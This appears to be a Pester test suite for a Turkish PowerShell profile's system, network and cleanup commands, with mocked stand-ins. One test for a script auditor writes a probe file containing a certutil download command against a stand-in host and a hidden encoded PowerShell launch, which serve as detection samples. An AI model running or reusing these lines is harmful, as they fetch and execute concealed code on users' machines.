#===========================================================================
# Tests - KaanProfile.ps1 system commands: ramtemizle, gameboost, temizle, and the network shortcuts
#===========================================================================
# Nothing here changes the machine: powercfg.exe, the cleaners and the network engines are stand-ins,
# temizle sees an empty folder listing, and ramtemizle runs only where the account cannot purge.

BeforeDiscovery {
    # -Skip is read at discovery, so this is set here, not in BeforeAll (where it was $null and never
    # skipped). The token, not the Administrators role, decides: a CI runner account outside that role
    # still held SeProfileSingleProcessPrivilege and really purged its standby list. Privilege names are
    # not localized, so this reads the same on a Turkish Windows.
    $script:canPurge = [bool](@(& (Join-Path $env:SystemRoot 'System32\whoami.exe') /priv 2>$null) -match 'SeProfileSingleProcessPrivilege')
}

BeforeAll {
    $script:repoRoot = (Resolve-Path (Join-Path $PSScriptRoot "..")).Path
    $script:profileAst = [System.Management.Automation.Language.Parser]::ParseFile((Join-Path $script:repoRoot 'assets\KaanProfile.ps1'), [ref]$null, [ref]$null)
    function script:Import-ProfileFunction {
        param([string]$Name)
        $definition = $script:profileAst.Find({ param($node) $node -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $node.Name -eq "global:$Name" }, $true)
        if (-not $definition) { throw "KaanProfile.ps1 does not define global:$Name" }
        . ([scriptblock]::Create($definition.Extent.Text))
    }
    foreach ($name in 'Write-KaanProfileTrace', 'Initialize-ArsenikTheme', 'Get-ArsenikColor', 'Format-ArsenikTruncate', 'Write-ArsenikBanner', 'Write-ArsenikKV',
        'Test-KaanProfileElevated', 'ramtemizle', 'Get-KaanProfileActivePowerScheme', 'gameboost',
        'oyunmodu-kapat', 'temizle', 'Get-KaanProfilePercentile', 'Get-KaanProfileDefaultGateway', 'Invoke-ArsenikPingZeroEngine', 'pingzero', 'bufferbloat', 'tracerate') {
        Import-ProfileFunction -Name $name
    }
    Set-Variable -Name 'KaanProfileTrace' -Scope Global -Value ([System.Collections.Generic.List[string]]::new())
}

Describe "ramtemizle" {
    BeforeEach { Mock Write-Host { } }

    It "changes nothing and reports `$false without an administrator shell" {
        Mock Test-KaanProfileElevated { $false }
        ramtemizle -PassThru | Should -BeFalse
    }

    It "purges the standby list through NtSetSystemInformation and trims working sets only on request" {
        $text = $script:profileAst.Find({ param($node) $node -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $node.Name -eq 'global:ramtemizle' }, $true).Extent.Text
        $text | Should -Match 'NtSetSystemInformation\(80, ref command'
        $text | Should -Match 'int command = 4;'
        $text | Should -Match 'if \(\$WorkingSet\) \{'
    }

    It "reports the purge result truthfully where the token cannot purge (it never purges in a test)" -Skip:$script:canPurge {
        # Without SeProfileSingleProcessPrivilege the call returns STATUS_PRIVILEGE_NOT_HELD and purges nothing
        Mock Test-KaanProfileElevated { $true }
        ramtemizle -PassThru | Should -BeFalse
        ((Get-Variable -Name 'KaanProfileTrace' -Scope Global -ValueOnly -ErrorAction SilentlyContinue) -join "`n") | Should -Match '0xC0000061'
    }
}

Describe "gameboost" {
    BeforeAll {
        $script:savedLocalAppData = $env:LOCALAPPDATA
        $script:balanced = '381b4222-f694-41f0-9685-ff5bb260df2e'
        $script:highPerformance = '8c5e7fda-e8bf-4a96-9a85-a6e23a8c635c'
        # powercfg.exe stand-in: a function wins over the application of the same name
        function global:powercfg.exe {
            $script:powercfgCalls.Add(($args -join ' '))
            if ($args[0] -eq '/getactivescheme') {
                $global:LASTEXITCODE = 0
                return "Power Scheme GUID: $($script:activeScheme)  (Plan)"
            }
            if ($args[0] -eq '/setactive') {
                if ($script:refuse -contains $args[1]) { $global:LASTEXITCODE = 1; return }
                $script:activeScheme = $args[1]
                $global:LASTEXITCODE = 0
            }
        }
    }

    AfterAll {
        $env:LOCALAPPDATA = $script:savedLocalAppData
        Remove-Item -Path 'function:global:powercfg.exe' -ErrorAction SilentlyContinue
    }

    BeforeEach {
        $env:LOCALAPPDATA = Join-Path $TestDrive ([guid]::NewGuid().ToString('N'))
        $script:powercfgCalls = [System.Collections.Generic.List[string]]::new()
        $script:activeScheme = $script:balanced
        $script:refuse = @()
        $script:statePath = Join-Path $env:LOCALAPPDATA 'KaanUtil\gameboost-guc-plani.txt'
        Mock Write-Host { }
        Mock ramtemizle { }
        Mock Clear-DnsClientCache { }
    }

    It "switches to High Performance and keeps the plan it replaced" {
        gameboost
        $script:activeScheme | Should -Be $script:highPerformance
        (Get-Content -LiteralPath $script:statePath -Raw).Trim() | Should -Be $script:balanced
    }

    It "goes back to the kept plan on -Undo and forgets it" {
        gameboost
        gameboost -Undo
        $script:activeScheme | Should -Be $script:balanced
        $script:statePath | Should -Not -Exist
    }

    It "keeps the first original when it runs again over a plan changed since" {
        gameboost
        $script:activeScheme = 'a1841308-3541-4fab-bc81-f71556f20b4a'
        gameboost
        (Get-Content -LiteralPath $script:statePath -Raw).Trim() | Should -Be $script:balanced
    }

    It "never falls back to Balanced when High Performance is missing (it used to, and called it High Performance)" {
        $script:activeScheme = 'a1841308-3541-4fab-bc81-f71556f20b4a'
        $script:refuse = @($script:highPerformance)
        gameboost
        $script:powercfgCalls | Should -Not -Contain "/setactive $($script:balanced)"
        $script:activeScheme | Should -Be 'a1841308-3541-4fab-bc81-f71556f20b4a'
        # Nothing changed, so nothing is kept to undo: a stale record would later be taken as "the previous plan"
        $script:statePath | Should -Not -Exist
    }

    It "says there is nothing to undo when it never changed the plan" {
        gameboost -Undo
        $script:powercfgCalls | Should -Not -Contain "/setactive $($script:balanced)"
        Should -Invoke Write-Host -ParameterFilter { $Object -like '*Kayitli onceki guc plani yok*' }
    }
}

Describe "temizle" {
    BeforeEach {
        Mock Write-Host { }
        Mock Get-ChildItem { @() }
        Mock Remove-Item { }
        Mock Clear-DnsClientCache { }
        Mock Clear-RecycleBin { }
    }

    It "leaves the Recycle Bin alone unless asked (it used to empty it on every run)" {
        temizle
        Should -Invoke Clear-RecycleBin -Times 0 -Exactly
    }

    It "empties the Recycle Bin with -GeriDonusum" {
        temizle -GeriDonusum
        Should -Invoke Clear-RecycleBin -Times 1 -Exactly
    }

    It "reports the age threshold it was given" {
        temizle -MinAgeHours 48
        Should -Invoke Write-Host -ParameterFilter { $Object -like '*48 saatten yeni*' }
    }
}

Describe "Network shortcuts" {
    BeforeEach { Mock Write-Host { } }

    It "pingzero measures every server at once through the parallel latency engine" {
        function global:Measure-KaanProfileLatency { param($Target, $Count, $TimeoutMs, $IntervalMs) $null = $Target, $Count, $TimeoutMs, $IntervalMs  }
        try {
            Mock Measure-KaanProfileLatency {
                foreach ($t in $Target) { [pscustomobject]@{ Name = $t.Name; Address = $t.Address; AvgMs = 20.0; JitterMs = 1.0; LossPct = 0; Replies = 10 } }
            }
            pingzero
            Should -Invoke Measure-KaanProfileLatency -Times 1 -Exactly -ParameterFilter { @($Target).Count -ge 6 -and $Count -eq 10 }
        } finally {
            Remove-Item -Path 'function:global:Measure-KaanProfileLatency' -ErrorAction SilentlyContinue
        }
    }

    It "bufferbloat -Cross runs the loaded-latency engine (it used to run only the Cloudflare speed test)" {
        function global:hiz-capraz { [System.Diagnostics.CodeAnalysis.SuppressMessageAttribute('PSUseApprovedVerbs', '', Justification = 'Public Turkish CLI command or compatibility helper name.')] param([switch]$CloudflareOnly, [switch]$WaveformOnly, [switch]$Json, [switch]$Web) $null = $CloudflareOnly, $WaveformOnly, $Json, $Web  }
        try {
            Mock hiz-capraz { }
            bufferbloat -Cross
            Should -Invoke hiz-capraz -Times 1 -Exactly -ParameterFilter { $WaveformOnly -and $CloudflareOnly }
        } finally {
            Remove-Item -Path 'function:global:hiz-capraz' -ErrorAction SilentlyContinue
        }
    }

    It "bufferbloat passes -Json on as a switch (it used to arrive as the text '-Json' and fail)" {
        function global:hiz-capraz { [System.Diagnostics.CodeAnalysis.SuppressMessageAttribute('PSUseApprovedVerbs', '', Justification = 'Public Turkish CLI command or compatibility helper name.')] param([switch]$CloudflareOnly, [switch]$WaveformOnly, [switch]$Json, [switch]$Web) $null = $CloudflareOnly, $WaveformOnly, $Json, $Web  }
        function global:waveform { param([switch]$Web, [switch]$Browser, [switch]$Json, [switch]$Quiet) $null = $Web, $Browser, $Json, $Quiet  }
        try {
            Mock hiz-capraz { }
            Mock waveform { }
            bufferbloat -Json
            bufferbloat -Cross -Json
            Should -Invoke waveform -Times 1 -Exactly -ParameterFilter { $Json }
            Should -Invoke hiz-capraz -Times 1 -Exactly -ParameterFilter { $Json -and $WaveformOnly }
        } finally {
            Remove-Item -Path 'function:global:hiz-capraz', 'function:global:waveform' -ErrorAction SilentlyContinue
        }
    }

    It "tracerate does not install a PyPI package without -Install" {
        $script:pipCalls = 0
        function global:fakepython { $script:pipCalls++ }
        try {
            Mock Get-Command { $null } -ParameterFilter { @($Name) -contains 'tracerate.exe' }
            Mock Get-Command { [pscustomobject]@{ Source = 'fakepython' } } -ParameterFilter { @($Name) -contains 'python.exe' }
            Mock Test-Path { $false }
            tracerate
            $script:pipCalls | Should -Be 0
            Should -Invoke Write-Host -ParameterFilter { $Object -like '*tracerate -Install*' }
        } finally {
            Remove-Item -Path 'function:global:fakepython' -ErrorAction SilentlyContinue
        }
    }
}

Describe "Round 4 hardened daily-driver profile commands (StrictMode)" {
    BeforeAll {
        foreach ($fnName in 'myip', 'benim-ip', 'dnsleaktest', 'dnsleak', 'ports', 'portlar', 'killport', 'findport', 'betik-incele', 'stealer-tara') {
            Import-ProfileFunction -Name $fnName
        }
    }

    It "myip -Json and benim-ip -Json return IPv4/IPv6 identity cleanly under StrictMode" {
        Mock Get-NetRoute { @([pscustomobject]@{ InterfaceIndex = 5 }) }
        Mock Get-NetIPAddress {
            param($AddressFamily)
            if ($AddressFamily -eq 'IPv6') {
                return @([pscustomobject]@{ IPAddress = '2001:db8::10'; PrefixLength = 64; AddressState = 'Preferred' })
            }
            return @([pscustomobject]@{ IPAddress = '192.168.1.55'; PrefixLength = 24; InterfaceAlias = 'Ethernet'; InterfaceIndex = 5; AddressState = 'Preferred' })
        }
        Mock Invoke-RestMethod {
            param($Uri)
            if ($Uri -like '*api6.ipify.org*') { return [pscustomobject]@{ ip = '2001:db8::99' } }
            return [pscustomobject]@{ ip = '198.51.100.77'; city = 'Ankara'; region = 'Ankara'; country = 'TR'; org = 'AS64512 Example' }
        }

        $res = & (Get-Command -Name 'benim-ip' -CommandType Function -ErrorAction Stop) -Json | ConvertFrom-Json
        $res.ExternalIp | Should -Be '198.51.100.77'
        $res.ExternalIpv6 | Should -Be '2001:db8::99'
        $res.City | Should -Be 'Ankara'
        @($res.LocalIpv6) | Should -Contain '2001:db8::10/64'
    }

    It "portlar -PublicOnly -Json, findport -Json, and killport deduplicate dual-stack PIDs and surface Stop-Process failures" {
        Mock Get-NetTCPConnection {
            param($State, $LocalPort)
            $null = $State
            $rows = @(
                [pscustomobject]@{ LocalPort = 8080; LocalAddress = '0.0.0.0';   OwningProcess = 4321; State = 'Listen' }
                [pscustomobject]@{ LocalPort = 8080; LocalAddress = '::';        OwningProcess = 4321; State = 'Listen' }
                [pscustomobject]@{ LocalPort = 3000; LocalAddress = '127.0.0.1'; OwningProcess = 5432; State = 'Listen' }
            )
            if ($null -ne $LocalPort -and @($LocalPort).Count -gt 0) { return @($rows | Where-Object { @($LocalPort) -contains $_.LocalPort }) }
            return $rows
        }
        Mock Get-Process {
            param($Id)
            $procs = @(
                [pscustomobject]@{ Id = 4321; ProcessName = 'node';   Path = 'C:\Tools\node.exe' }
                [pscustomobject]@{ Id = 5432; ProcessName = 'python'; Path = 'C:\Tools\python.exe' }
            )
            if ($null -ne $Id -and @($Id).Count -gt 0) { return @($procs | Where-Object { @($Id) -contains $_.Id }) }
            return $procs
        }
        Mock Write-Host { }
        Mock Write-Warning { }
        Mock Stop-Process { throw 'Access is denied' }

        $pub = & (Get-Command -Name 'portlar' -CommandType Function -ErrorAction Stop) -PublicOnly -Json | ConvertFrom-Json
        $pub.Count | Should -Be 2
        $pub.PublicOnly | Should -BeTrue

        $fp = 8080, 8080 | findport -Json | ConvertFrom-Json
        $fp.Count | Should -Be 2
        @($fp.Matches)[0].Process | Should -Be 'node'

        killport -Port 8080 -WhatIf
        Should -Invoke Stop-Process -Times 0 -Exactly

        killport -Port 8080
        Should -Invoke Stop-Process -Times 1 -Exactly
        Should -Invoke Write-Warning -Times 1 -Exactly -ParameterFilter { $Message -like '*sonlandirilamadi*' }
    }

    It "dnsleaktest -Json handles partial NextDNS JSON, IPv6 recursors, and does not mask ISS leaks" {
        Mock Get-DnsClientServerAddress { @([pscustomobject]@{ InterfaceAlias = 'Ethernet'; ServerAddresses = @('1.1.1.1') }) }
        Mock Invoke-RestMethod {
            param($Uri)
            if ($Uri -like '*test.nextdns.io*') { return [pscustomobject]@{ status = 'ok'; protocol = 'DOH'; server = 'ist-1' } }
            throw 'skip external api'
        }
        Mock Resolve-DnsName {
            param($Name)
            if ($Name -eq 'o-o.myaddr.l.google.com') {
                return @([pscustomobject]@{ Strings = @('2606:4700:4700::1111') })
            }
            return @([pscustomobject]@{ Strings = @('ns', '1.1.1.1') })
        }

        $res = dnsleak -Json -TimeoutSec 1 | ConvertFrom-Json
        $res.NextDns.Active | Should -BeTrue
        $res.TotalRecursors | Should -Be 2
        $res.Verdict | Should -Be 'NO_ISP_LEAK'
    }

    It "betik-incele -Json detects LOLBAS certutil/mshta and hidden encoded PowerShell patterns" {
        $probeFile = Join-Path $TestDrive 'probe_lolbas.ps1'
        [IO.File]::WriteAllText($probeFile, "certutil.exe -urlcache -f https://example.invalid/a.bin`r`npowershell -w hidden -enc AAAA", [Text.Encoding]::UTF8)

        $audit = betik-incele -Path $probeFile -Json | ConvertFrom-Json
        $audit.Found | Should -BeTrue
        $audit.Clean | Should -BeFalse
        $audit.ThreatCount | Should -BeGreaterOrEqual 2
    }
}
